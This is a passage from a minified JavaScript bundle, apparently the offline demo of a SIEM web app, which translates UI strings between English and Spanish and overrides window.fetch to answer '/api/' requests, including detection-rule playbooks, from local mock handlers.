estado`],[`Contractor`,`Contratista`]],Qc={en:new Map(Zc.map(([e,t])=>[t,e])),es:new Map(Zc)};function $c(e,t){return typeof t==`string`?Qc[e].get(t)??t:Array.isArray(t)?t.map(t=>$c(e,t)):typeof t!=`object`||!t?t:Object.fromEntries(Object.entries(t).map(([t,n])=>[t,$c(e,n)]))}var el={today:2400,before:2300},tl=e=>y.get(`${st}/rules/:id/playbook`,async({params:t,request:n})=>{let{lang:r}=ee.parse(O(n)),i=()=>E(404,`Not Found`,`No playbook for this rule`),a=qc().rules.find(({id:e})=>e===t.id);if(!a)return i();let o=await e(`/ambar-siem/playbooks/${a.id}.json`);if(!o.ok)return i();let{playbooks:s,generated:c}=await o.json(),{id:l,title:u,author:d,url:f,license:p}=a,m={ruleId:l,lang:r,playbook:s[r],rule:{title:u,author:d,url:f,license:p},generated:c,ruleChanged:null};return b.json(m)});function nl(e){let t=e.target instanceof Element?e.target.closest(`a[download]`):null;t instanceof HTMLAnchorElement&&t.pathname.startsWith(`/api/`)&&(e.preventDefault(),window.fetch(t.href).then(async e=>{let n=/filename="([^"]+)"/.exec(e.headers.get(`content-disposition`)??``)?.[1],r=e.headers.get(`content-type`)??void 0;e.ok&&kt(n??t.download,await e.text(),r)}))}async function rl(e){if(!/^application\/json\b/.test(e.headers.get(`content-type`)??``))return e;let{lang:t}=document.documentElement,n=$c(Et(t)?t:Dt(),await e.json()),{status:r,headers:i}=e;return new Response(JSON.stringify(n),{status:r,headers:i})}function il(){Jc(Mr({ordinary:el})),qr();let e=window.fetch.bind(window),t=[tl(e),...Yc];return window.fetch=async(n,r)=>{let i=new Request(n,r);if(!new URL(i.url).pathname.startsWith(`/api/`))return e(i);let a=await wt(t,i);return a?rl(a):new Response(null,{status:404})},document.addEventListener(`click`,nl),Xc(qc)}export{il as startDemo};